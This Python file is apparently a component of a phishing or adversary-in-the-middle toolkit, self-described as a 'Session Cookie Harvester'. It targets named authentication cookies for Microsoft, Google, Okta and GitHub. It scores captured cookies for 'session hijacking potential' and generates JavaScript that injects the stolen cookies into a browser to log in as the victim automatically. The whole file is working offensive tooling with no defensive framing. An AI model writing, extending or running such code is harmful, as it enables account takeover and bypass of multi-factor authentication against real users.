import logging
import json
from typing import Dict, Any, List, Optional

class TycoonEngine:
    """Project OVERLORD: Tycoon-tier Session Cookie Harvester and Analyzer."""
    
    def __init__(self):
        # Targeting session-critical cookies for major providers
        self.priority_cookies = {
            "microsoft": ["ESTSAUTH", "ESTSAUTHPERSISTENT", "ESTSAUTHLIGHT", "RPSSecAuth", "SignInStateCookie"],
            "google": ["SID", "HSID", "SSID", "APISID", "SAPISID", "OSID"],
            "okta": ["sid", "idx", "DT"],
            "github": ["user_session", "__Host-user_session_same_site"]
        }

    def analyze_captured_cookies(self, cookies: Dict[str, Any]) -> Dict[str, Any]:
        """
        Analyzes a set of captured cookies to identify session hijacking potential.
        
        Args:
            cookies: Dictionary of cookies {domain: {path: {name: {value: ...}}}}
            
        Returns:
            Analysis report.
        """
        logging.info("[*] Tycoon: Analyzing captured cookies...")
        
        findings = []
        identified_provider = "unknown"
        
        # Flatten cookies for easy search
        flat_cookies = []
        for domain, paths in cookies.items():
            for path, names in paths.items():
                for name, details in names.items():
                    flat_cookies.append({
                        "domain": domain,
                        "path": path,
                        "name": name,
                        "value": details.get("Value", details.get("value", ""))
                    })

        # Check against priority lists
        for provider, targets in self.priority_cookies.items():
            matches = [c for c in flat_cookies if c["name"] in targets]
            if matches:
                identified_provider = provider
                findings.append({
                    "provider": provider,
                    "matched_count": len(matches),
                    "targets_found": [m["name"] for m in matches]
                })

        return {
            "is_session_active": len(findings) > 0,
            "provider": identified_provider,
            "findings": findings,
            "total_cookies": len(flat_cookies)
        }

    def generate_cookie_import_script(self, cookies: Dict[str, Any]) -> str:
        """Generates a JavaScript snippet to import these cookies into a browser."""
        # This would be used in our 'Puppeteer God' mode to auto-login
        js_code = []
        for domain, paths in cookies.items():
            for path, names in paths.items():
                for name, details in names.items():
                    val = details.get("Value", details.get("value", ""))
                    js_code.append(f"document.cookie = '{name}={val}; domain={domain}; path={path}; Secure; SameSite=None';")
        
        return "\n".join(js_code)
